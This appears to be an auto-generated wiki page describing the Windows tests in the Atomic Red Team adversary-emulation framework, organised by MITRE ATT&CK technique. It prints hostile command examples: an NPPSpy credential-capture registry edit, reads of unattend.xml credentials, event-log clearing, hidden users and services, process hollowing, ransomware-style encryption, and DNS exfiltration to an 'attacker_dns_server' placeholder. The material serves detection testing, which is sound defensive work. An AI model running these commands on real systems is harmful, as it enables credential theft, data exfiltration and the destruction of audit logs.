<!-- source: DeepWiki mcp.deepwiki.com · repo redcanaryco/atomic-red-team · page 4 Windows-specific Techniques · fetched 2026-11-19 -->

# Windows-specific Techniques

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [atomics/T1003/T1003.md](atomics/T1003/T1003.md)
- [atomics/T1016.001/T1016.001.md](atomics/T1016.001/T1016.001.md)
- [atomics/T1016.001/T1016.001.yaml](atomics/T1016.001/T1016.001.yaml)
- [atomics/T1040/T1040.yaml](atomics/T1040/T1040.yaml)
- [atomics/T1040/src/linux_pcapdemo.c](atomics/T1040/src/linux_pcapdemo.c)
- [atomics/T1048/T1048.md](atomics/T1048/T1048.md)
- [atomics/T1048/T1048.yaml](atomics/T1048/T1048.yaml)
- [atomics/T1053.005/T1053.005.yaml](atomics/T1053.005/T1053.005.yaml)
- [atomics/T1055.012/T1055.012.yaml](atomics/T1055.012/T1055.012.yaml)
- [atomics/T1055.012/src/T1055.012-macrocode.txt](atomics/T1055.012/src/T1055.012-macrocode.txt)
- [atomics/T1055/T1055.yaml](atomics/T1055/T1055.yaml)
- [atomics/T1059.005/T1059.005.yaml](atomics/T1059.005/T1059.005.yaml)
- [atomics/T1059.006/T1059.006.yaml](atomics/T1059.006/T1059.006.yaml)
- [atomics/T1070.001/T1070.001.yaml](atomics/T1070.001/T1070.001.yaml)
- [atomics/T1083/T1083.md](atomics/T1083/T1083.md)
- [atomics/T1115/T1115.yaml](atomics/T1115/T1115.yaml)
- [atomics/T1204.002/T1204.002.yaml](atomics/T1204.002/T1204.002.yaml)
- [atomics/T1204.002/bin/mirrorblast_emulation.xlsm](atomics/T1204.002/bin/mirrorblast_emulation.xlsm)
- [atomics/T1204.002/src/Mirror Blast.txt](atomics/T1204.002/src/Mirror Blast.txt)
- [atomics/T1204.002/src/test9-GenericPayloadDownload.txt](atomics/T1204.002/src/test9-GenericPayloadDownload.txt)
- [atomics/T1204.002/src/test9-example-payload.txt](atomics/T1204.002/src/test9-example-payload.txt)
- [atomics/T1218/T1218.yaml](atomics/T1218/T1218.yaml)
- [atomics/T1486/T1486.yaml](atomics/T1486/T1486.yaml)
- [atomics/T1552.001/T1552.001.yaml](atomics/T1552.001/T1552.001.yaml)
- [atomics/T1560.002/T1560.002.md](atomics/T1560.002/T1560.002.md)
- [atomics/T1560.002/T1560.002.yaml](atomics/T1560.002/T1560.002.yaml)
- [atomics/T1564/T1564.yaml](atomics/T1564/T1564.yaml)
- [atomics/T1566.001/T1566.001.yaml](atomics/T1566.001/T1566.001.yaml)
- [atomics/T1571/T1571.yaml](atomics/T1571/T1571.yaml)

</details>



This page documents Windows-specific testing techniques implemented in the Atomic Red Team framework. These techniques simulate adversarial tactics specifically targeting Windows operating systems, providing security teams with realistic tests to validate detection and response capabilities. For Linux and macOS specific techniques, see [Linux and macOS Techniques](#5).

## Overview of Windows-specific Techniques

Windows-specific techniques leverage the unique characteristics of Windows operating systems, including built-in utilities, API calls, registry manipulation, and system services. These tests are organized according to the MITRE ATT&CK framework categories.

```mermaid
graph LR
    WinTech["Windows-specific Techniques"]
    
    Cred["Credential Access"]
    Exec["Execution"]
    DefEv["Defense Evasion"]
    Disc["Discovery"]
    CollEx["Collection & Exfiltration"]
    Impact["Impact"]
    
    WinTech --> Cred
    WinTech --> Exec
    WinTech --> DefEv
    WinTech --> Disc
    WinTech --> CollEx
    WinTech --> Impact
    
    Cred --> T1003["T1003: OS Credential Dumping"]
    Cred --> T1552["T1552.001: Credentials In Files"]
    Cred --> T1115["T1115: Clipboard Data"]
    
    Exec --> T1218["T1218: Signed Binary Proxy Execution"]
    Exec --> T1204["T1204.002: Malicious File Execution"]
    Exec --> T1059_005["T1059.005: Visual Basic"]
    Exec --> T1053["T1053.005: Scheduled Task"]
    
    DefEv --> T1055["T1055: Process Injection"]
    DefEv --> T1055_012["T1055.012: Process Hollowing"]
    DefEv --> T1564["T1564: Hide Artifacts"]
    DefEv --> T1070["T1070.001: Clear Event Logs"]
    
    Disc --> T1083["T1083: File and Directory Discovery"]
    Disc --> T1016["T1016.001: Internet Connection Discovery"]
    Disc --> T1040["T1040: Network Sniffing"]
    
    CollEx --> T1560["T1560.002: Archive via Library"]
    CollEx --> T1048["T1048: Exfiltration Over Alternative Protocol"]
    
    Impact --> T1486["T1486: Data Encrypted for Impact"]
```

Sources: [atomics/T1003/T1003.md](), [atomics/T1218/T1218.yaml](), [atomics/T1055/T1055.yaml](), [atomics/T1053.005/T1053.005.yaml](), [atomics/T1486/T1486.yaml](), [atomics/T1204.002/T1204.002.yaml](), [atomics/T1552.001/T1552.001.yaml]()

## Relationship Between Techniques and Windows Components

Windows-specific techniques interact with various system components, as illustrated in the following diagram:

```mermaid
graph TB
    subgraph "Windows System Components"
        WinAPI["Windows API"]
        Registry["Windows Registry"]
        EventLog["Event Logs"]
        Processes["Running Processes"]
        Tasks["Task Scheduler"]
        Clipboard["System Clipboard"]
        FileSystem["File System"]
    end
    
    subgraph "Credential Access"
        T1003["T1003: OS Credential Dumping"] --> |"Uses Win32 API to access credentials"| WinAPI
        T1003 --> |"Dumps memory from processes like LSASS"| Processes
        T1552["T1552.001: Credentials In Files"] --> |"Searches for credential files"| FileSystem
        T1115["T1115: Clipboard Data"] --> |"Accesses clipboard using Windows APIs"| Clipboard
    end
    
    subgraph "Defense Evasion"
        T1055["T1055: Process Injection"] --> |"Uses CreateRemoteThread and other API calls"| WinAPI
        T1055 --> |"Injects code into legitimate processes"| Processes
        T1070["T1070.001: Clear Event Logs"] --> |"Clears logs using wevtutil or PowerShell"| EventLog
        T1564["T1564: Hide Artifacts"] --> |"Modifies registry to hide services"| Registry
    end
    
    subgraph "Execution"
        T1218["T1218: Signed Binary Proxy Execution"] --> |"Uses signed Windows binaries like mavinject"| Processes
        T1053["T1053.005: Scheduled Task"] --> |"Creates and modifies scheduled tasks"| Tasks
        T1053 --> |"May store task info in registry"| Registry
    end
    
    subgraph "Discovery"
        T1083["T1083: File and Directory Discovery"] --> |"Enumerates files and directories"| FileSystem
        T1040["T1040: Network Sniffing"] --> |"Uses Windows packet capture capabilities"| WinAPI
    end
```

Sources: [atomics/T1003/T1003.md](), [atomics/T1055/T1055.yaml](), [atomics/T1070.001/T1070.001.yaml](), [atomics/T1218/T1218.yaml](), [atomics/T1053.005/T1053.005.yaml](), [atomics/T1083/T1083.md](), [atomics/T1040/T1040.yaml]()

## Credential Access Techniques

### OS Credential Dumping (T1003)

Adversaries extract credentials from Windows memory or storage to gain access to accounts, bypass authentication, or move laterally.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| Gsecdump | Uses Gsecdump tool to dump password hashes | Command-line executable with `/a` flag |
| NPPSpy | Modifies registry to capture credentials during logon | Registry modification of `PROVIDERORDER` value |
| Svchost Dump | Targets svchost.exe to extract RDP credentials | Uses rundll32.exe with comsvcs.dll, MiniDump function |
| IIS Credentials | Extracts credentials from IIS configurations | Uses AppCmd.exe to list configuration data |
| Credential Manager | Accesses stored credentials in Windows | Uses native Windows commands or keymgr.dll |

Example - NPPSpy Registry Modification:
```powershell
Copy-Item "PathToAtomicsFolder\..\ExternalPayloads\NPPSPY.dll" -Destination "C:\Windows\System32"
$path = Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\NetworkProvider\Order" -Name PROVIDERORDER
$UpdatedValue = $Path.PROVIDERORDER + ",NPPSpy"
Set-ItemProperty -Path $Path.PSPath -Name "PROVIDERORDER" -Value $UpdatedValue
```

Sources: [atomics/T1003/T1003.md:90-119]()

### Credentials In Files (T1552.001)

Adversaries search for and extract credentials from files stored on disk.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| Unattend.xml Files | Searches for stored credentials in Windows installation files | Command Prompt `type` command |
| Findstr Password Extraction | Uses findstr to search for passwords in files | `findstr /si pass` command |
| WinPwn Tools | Uses WinPwn module for credential discovery | PowerShell scripts for credential hunting |
| Credential Manager Files | Lists files where credentials are stored | PowerShell or Command Prompt commands |

Example - Access unattend.xml:
```cmd
type C:\Windows\Panther\unattend.xml
type C:\Windows\Panther\Unattend\unattend.xml
```

Sources: [atomics/T1552.001/T1552.001.yaml:59-71]()

### Clipboard Data (T1115)

Adversaries access the Windows clipboard to extract sensitive information.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| Command Prompt | Stores data in clipboard via `clip` command | Uses `clip` command to store output |
| PowerShell | Uses PowerShell to access clipboard | Uses `Get-Clipboard` cmdlet |
| VBA | Uses VBA macros to access clipboard | Office macros for clipboard access |

Example - PowerShell Clipboard Execution:
```powershell
echo Get-Process | clip
Get-Clipboard | iex
```

Sources: [atomics/T1115/T1115.yaml:18-28]()

## Execution Techniques

### Signed Binary Proxy Execution (T1218)

Adversaries leverage legitimate, signed Windows binaries to proxy execution of malicious code, evading application whitelisting.

```mermaid
graph TD
    T1218["T1218: Signed Binary Proxy Execution"]
    
    Mavinject["mavinject.exe"]
    CimProvider["Register-CimProvider.exe"]
    InfDefault["InfDefaultInstall.exe"]
    Protocol["ProtocolHandler.exe"]
    Workflow["Microsoft.Workflow.Compiler.exe"]
    DiskShadow["DiskShadow.exe"]
    Wuauclt["Wuauclt.exe"]
    CustomShell["CustomShellHost.exe"]
    Msedge["msedge.exe"]
    
    T1218 --> Mavinject
    T1218 --> CimProvider
    T1218 --> InfDefault
    T1218 --> Protocol
    T1218 --> Workflow
    T1218 --> DiskShadow
    T1218 --> Wuauclt
    T1218 --> CustomShell
    T1218 --> Msedge
    
    Mavinject --> MavInjectCommand["mavinject.exe {PID} /INJECTRUNNING {DLL_PATH}"]
    CimProvider --> CimCommand["Register-CimProvider.exe -Path {DLL_PATH}"]
    InfDefault --> InfCommand["InfDefaultInstall.exe {INF_FILE}"]
    Wuauclt --> WuauCommand["wuauclt.exe /UpdateDeploymentProvider {DLL_PATH} /RunHandlerComServer"]
```

Sources: [atomics/T1218/T1218.yaml:1-419]()

#### Key Implementation Methods:

| Binary | Description | Example Implementation |
|--------|-------------|------------------------|
| mavinject.exe | Injects DLLs into running processes | `mavinject.exe {PID} /INJECTRUNNING {DLL_PATH}` |
| Register-CimProvider.exe | Executes arbitrary DLLs | `C:\Windows\SysWow64\Register-CimProvider.exe -Path "{DLL_PATH}"` |
| InfDefaultInstall.exe | Executes commands through INF files | `InfDefaultInstall.exe "{INF_FILE}"` |
| ProtocolHandler.exe | Executes code through URL protocols | `{ProtocolHandler} "ms-word:nft\|u\|{URL}"` |
| Microsoft.Workflow.Compiler.exe | Executes malicious code through XML | `{MWC_PATH}\{MWC_NAME} "{XML_FILE}" output.txt` |
| DiskShadow.exe | Executes commands from script files | `diskshadow.exe -S {SCRIPT_FILE}` |
| Wuauclt.exe | Loads arbitrary DLLs | `wuauclt.exe /UpdateDeploymentProvider "{DLL_PATH}" /RunHandlerComServer` |

Sources: [atomics/T1218/T1218.yaml:29-34](), [atomics/T1218/T1218.yaml:55-57](), [atomics/T1218/T1218.yaml:80-82](), [atomics/T1218/T1218.yaml:109-111](), [atomics/T1218/T1218.yaml:140-141](), [atomics/T1218/T1218.yaml:244-245](), [atomics/T1218/T1218.yaml:269-271]()

### Scheduled Task/Job (T1053.005)

Adversaries create scheduled tasks to execute malicious code, establish persistence, or elevate privileges.

#### Key Implementation Methods:

| Method | Description | Example Implementation |
|--------|-------------|------------------------|
| Startup Scripts | Tasks that run on system startup | `schtasks /create /tn "T1053_005_OnStartup" /sc onstart /ru system /tr "cmd.exe /c calc.exe"` |
| Remote Task Creation | Creating tasks on remote systems | `SCHTASKS /Create /S {TARGET} /RU {USERNAME} /RP {PASSWORD} /TN "Atomic task" /TR "{COMMAND}" /SC daily /ST {TIME}` |
| PowerShell Task Creation | Using PowerShell cmdlets | `Register-ScheduledTask` with New-ScheduledTaskAction |
| VBA Task Scheduling | Creating tasks via Office macros | VBA code executing the Task Scheduler COM objects |
| WMI Task Creation | Using WMI to create tasks | `Invoke-CimMethod` with PS_ScheduledTask class |
| Registry Command Tasks | Storing commands in registry | `reg add HKCU\SOFTWARE\ATOMIC-T1053.005 /v test /t REG_SZ /d {BASE64_COMMAND}` |
| Ghost Tasks | Creating tasks via registry manipulation | Direct registry key manipulation under Schedule\TaskCache\Tree |

Example - PowerShell Scheduled Task:
```powershell
$Action = New-ScheduledTaskAction -Execute "calc.exe"
$Trigger = New-ScheduledTaskTrigger -AtLogon
$User = New-ScheduledTaskPrincipal -GroupId "BUILTIN\Administrators" -RunLevel Highest
$Set = New-ScheduledTaskSettingsSet
$object = New-ScheduledTask -Action $Action -Principal $User -Trigger $Trigger -Settings $Set
Register-ScheduledTask AtomicTask -InputObject $object
```

Sources: [atomics/T1053.005/T1053.005.yaml:84-96]()

### Malicious File Execution (T1204.002)

Adversaries trick users into executing malicious files, often disguised as legitimate documents.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| Office Macros | VBA macros in Office documents | OSTap style macros, Excel 4.0 macros |
| Malicious JavaScript | JS code that downloads/executes malware | Various JavaScript techniques |
| LNK Files | Shortcut files with malicious commands | Specially crafted .lnk files |
| MirrorBlast Emulation | Emulates specific malware behavior | Excel file with specific code patterns |

Example - OSTap Style Macro:
```powershell
$macrocode = "   Open `"#{jse_path}`" For Output As #1`n   Write #1, `"WScript.Quit`"`n   Close #1`n   Shell`$ `"cscript.exe #{jse_path}`"`n"
Invoke-MalDoc -macroCode $macrocode -officeProduct "#{ms_product}"
```

Sources: [atomics/T1204.002/T1204.002.yaml:38-45]()

### Visual Basic Execution (T1059.005)

Adversaries use Visual Basic for Applications (VBA) or VBScript to execute malicious code.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| System Information Gathering | VBS that collects system information | Uses cscript to execute .vbs files |
| Encoded VBS Execution | Executing encoded VBS from documents | Uses VBA to execute encoded VBS |
| Memory Extraction via VBA | Extracting data from memory | Using VBA pointer manipulation |

Example - System Information Gathering:
```powershell
cscript "#{vbscript}" > $env:TEMP\T1059.005.out.txt
```

Sources: [atomics/T1059.005/T1059.005.yaml:26-30]()

## Defense Evasion Techniques

### Process Injection (T1055)

Adversaries inject code into legitimate processes to evade defenses and hide malicious activity.

```mermaid
graph TD
    T1055["T1055: Process Injection"]
    
    VBA["VBA Shellcode Injection"]
    Remote["Remote Process Injection"]
    Section["Section View Injection"]
    Dirty["Dirty Vanity Injection"]
    RWX["Read-Write-Execute Injection"]
    CreateThread["CreateThread Injection"]
    UUID["UUID Custom Injection"]
    
    T1055 --> VBA
    T1055 --> Remote
    T1055 --> Section
    T1055 --> Dirty
    T1055 --> RWX
    T1055 --> CreateThread
    T1055 --> UUID
    
    Remote --> LSASS["LSASS Injection via Mimikatz"]
    Remote --> RtlCreateThread["RtlCreateUserThread"]
    Remote --> CreateRemoteThread["CreateRemoteThread"]
    
    CreateThread --> CreateThreadNative["CreateThread Native"]
    CreateThread --> EtwpCreateEtwThread["EtwpCreateEtwThread"]
    CreateThread --> UuidFromStringA["UuidFromStringA"]
```

Sources: [atomics/T1055/T1055.yaml:1-394]()

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| VBA Shellcode Injection | Injects shellcode via VBA | Office macros with shellcode injection |
| Remote Process Injection | Injects into other processes | Mimikatz techniques, CreateRemoteThread |
| Section View Injection | Creates section objects | Section object manipulation |
| Process Hollowing | Replaces process memory | Specific variant covered in T1055.012 |
| Go-based Injection Methods | Using Go for injection | Various Go-based techniques |

Example - Section View Injection:
```powershell
$notepad = Start-Process notepad -passthru
Start-Process "$PathToAtomicsFolder\T1055\bin\x64\InjectView.exe"
```

Sources: [atomics/T1055/T1055.yaml:107-112]()

### Process Hollowing (T1055.012)

Process Hollowing is a specific injection technique where a legitimate process is started in a suspended state, its memory replaced with malicious code.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| PowerShell Process Hollowing | Uses PowerShell to hollow processes | PowerShell script for hollowing |
| RunPE via VBA | Office macros that perform hollowing | VBA macros implementing RunPE technique |

Example - PowerShell Process Hollowing:
```powershell
. "$PathToAtomicsFolder\T1055.012\src\Start-Hollow.ps1"
$ppid=Get-Process #{parent_process_name} | select -expand id
Start-Hollow -Sponsor "#{sponsor_binary_path}" -Hollow "#{hollow_binary_path}" -ParentPID $ppid -Verbose
```

Sources: [atomics/T1055.012/T1055.012.yaml:29-34]()

### Hide Artifacts (T1564)

Adversaries hide evidence of intrusion or malicious activity.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| Binary Extraction | Extracting binaries from inside other files | Office VBA techniques |
| Hidden Users | Creating users with special characters | Special user creation commands |
| Hidden Services | Modifying service security descriptors | sc.exe with sdset commands |
| Execution with NirCmd | Using NirCmd for command execution | NirCmd command execution |

Example - Creating a Hidden User:
```cmd
net user $ ATOMIC123! /add /active:yes
```

Example - Hide a Service:
```cmd
sc.exe create #{service_name} binPath= "#{executable_command}"
sc sdset #{service_name} "D:(D;;DCLCWPDTSD;;;IU)(D;;DCLCWPDTSD;;;SU)(D;;DCLCWPDTSD;;;BA)(A;;CCLCSWLOCRRC;;;IU)(A;;CCLCSWLOCRRC;;;SU)(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)S:(AU;FA;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;WD)"
```

Sources: [atomics/T1564/T1564.yaml:48-52](), [atomics/T1564/T1564.yaml:84-88]()

### Clear Windows Event Logs (T1070.001)

Adversaries clear Windows Event Logs to hide evidence of intrusion or malicious activity.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| Wevtutil | Using the wevtutil command line tool | `wevtutil cl` command |
| PowerShell Clear-EventLog | Using PowerShell cmdlets | Clear-EventLog cmdlet |
| VBA Event Log Clearing | Using VBA to clear logs | VBA code with WMI calls |

Example - Clear Logs with Wevtutil:
```cmd
wevtutil cl #{log_name}
```

Example - PowerShell Clear-EventLog:
```powershell
$logs = Get-EventLog -List | ForEach-Object {$_.Log}
$logs | ForEach-Object {Clear-EventLog -LogName $_ }
```

Sources: [atomics/T1070.001/T1070.001.yaml:17-18](), [atomics/T1070.001/T1070.001.yaml:29-33]()

## Discovery Techniques

### File and Directory Discovery (T1083)

Adversaries enumerate files and directories to gather information about the system.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| CMD Directory Commands | Using dir, tree, etc. | Various cmd.exe commands |
| PowerShell Directory Commands | Using Get-ChildItem, ls, etc. | PowerShell cmdlets |
| Specialized Directory Enumeration | Techniques mimicking malware | MAZE ransomware emulation |
| DirLister | Using DirLister executable | 3rd party application |

Example - Command Prompt Discovery:
```cmd
dir /s c:\ >> #{output_file}
dir /s "c:\Documents and Settings" >> #{output_file}
dir /s "c:\Program Files\" >> #{output_file}
dir "%systemdrive%\Users\*.*" >> #{output_file}
dir "%userprofile%\AppData\Roaming\Microsoft\Windows\Recent\*.*" >> #{output_file}
dir "%userprofile%\Desktop\*.*" >> #{output_file}
tree /F >> #{output_file}
```

Example - PowerShell Discovery:
```powershell
ls -recurse
get-childitem -recurse
gci -recurse
```

Sources: [atomics/T1083/T1083.md:52-61](), [atomics/T1083/T1083.md:89-95]()

### Internet Connection Discovery (T1016.001)

Adversaries check for internet connectivity to determine if command and control communications are possible.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| Ping | Using the ping command | ping command with arguments |
| Test-NetConnection | Using PowerShell cmdlets | Various Test-NetConnection protocols |

Example - PowerShell Network Testing:
```powershell
Test-NetConnection -ComputerName #{target}
Test-NetConnection -CommonTCPPort HTTP -ComputerName #{target}
Test-NetConnection -CommonTCPPort SMB -ComputerName #{target}
```

Sources: [atomics/T1016.001/T1016.001.yaml:48-52](), [atomics/T1016.001/T1016.001.yaml:65-68](), [atomics/T1016.001/T1016.001.yaml:82-84]()

### Network Sniffing (T1040)

Adversaries capture network traffic to gather sensitive information.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| Windows Internal Packet Capture | Using built-in Windows tools | netsh trace commands |
| Pktmon Capture | Using pktmon.exe | pktmon.exe start/stop commands |
| PowerShell Network Sniffing | Using PowerShell | PowerShell network capture cmdlets |

Example - Windows Internal Packet Capture:
```cmd
netsh trace start capture=yes tracefile=%temp%\trace.etl maxsize=10
```

Example - Windows Pktmon:
```cmd
pktmon.exe start --etw -f %TEMP%\t1040.etl
pktmon.exe stop
```

Example - PowerShell Network Capture:
```powershell
New-NetEventSession -Name Capture007 -LocalFilePath "$ENV:Temp\sniff.etl"
Add-NetEventPacketCaptureProvider -SessionName Capture007 -TruncationLength 100
Start-NetEventSession -Name Capture007
Stop-NetEventSession -Name Capture007
```

Sources: [atomics/T1040/T1040.yaml:144-146](), [atomics/T1040/T1040.yaml:161-165](), [atomics/T1040/T1040.yaml:452-457]()

## Impact Techniques

### Data Encrypted for Impact (T1486)

Adversaries encrypt data on target systems to disrupt business operations.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| Ransomware Note Creation | Creating ransom notes | Command line file creation |
| GPG4Win Encryption | Using GPG4Win | Command line encryption |
| DiskCryptor | Using DiskCryptor | Using dcrypt.exe |
| Akira Ransomware Emulation | Emulating specific ransomware | Creating .akira files and ransom notes |

Example - PureLocker Ransom Note:
```cmd
echo T1486 - Purelocker Ransom Note > %USERPROFILE%\Desktop\YOUR_FILES.txt
```

Example - GPG4Win Encryption:
```powershell
cmd /c "`"C:\Program Files (x86)\GnuPG\bin\gpg.exe`" --passphrase 'SomeParaphraseBlah' --batch --yes -c `"#{File_to_Encrypt_Location}`""
```

Sources: [atomics/T1486/T1486.yaml:172-178](), [atomics/T1486/T1486.yaml:274-277]()

## Collection and Exfiltration Techniques

### Exfiltration Over Alternative Protocol (T1048)

Adversaries use non-standard protocols to exfiltrate data.

#### Key Implementation Methods:

| Method | Description | Implementation |
|--------|-------------|----------------|
| SSH Exfiltration | Using SSH for data exfiltration | SSH commands for data transfer |
| DNS Exfiltration | Using DNS queries to exfiltrate data | DNS-based data exfiltration tools |

Example - DNS Exfiltration:
```powershell
Import-Module "#{ps_module}"
Invoke-DNSExfiltrator -i "#{ps_module}" -d #{domain} -p #{password} -doh #{doh} -t #{time} #{encoding}
```

Example - DNS Queries via Dig:
```bash
dig @#{attacker_dns_server} -p #{dns_port} $(echo "#{secret_info}" | base64).google.com
```

Sources: [atomics/T1048/T1048.yaml:132-135](), [atomics/T1048/T1048.yaml:182-183]()

## Summary

Windows-specific techniques in the Atomic Red Team framework provide a comprehensive set of tests for validating security controls on Windows environments. These tests span multiple MITRE ATT&CK tactics and techniques, focusing on Windows-specific APIs, tools, registry keys, and system components. Security teams can use these tests to evaluate their detection and response capabilities against realistic threat scenarios.

The tests are implemented using various scripting languages and tools native to Windows, including PowerShell, VBA, Command Prompt, and legitimate Windows binaries. This ensures that the tests accurately simulate real-world adversary behavior and helps identify gaps in security controls specific to Windows environments.

Sources: [atomics/T1003/T1003.md](), [atomics/T1218/T1218.yaml](), [atomics/T1055/T1055.yaml](), [atomics/T1053.005/T1053.005.yaml](), [atomics/T1486/T1486.yaml](), [atomics/T1204.002/T1204.002.yaml](), [atomics/T1552.001/T1552.001.yaml](), [atomics/T1040/T1040.yaml](), [atomics/T1048/T1048.yaml](), [atomics/T1564/T1564.yaml](), [atomics/T1070.001/T1070.001.yaml](), [atomics/T1083/T1083.md](), [atomics/T1016.001/T1016.001.yaml]()

---

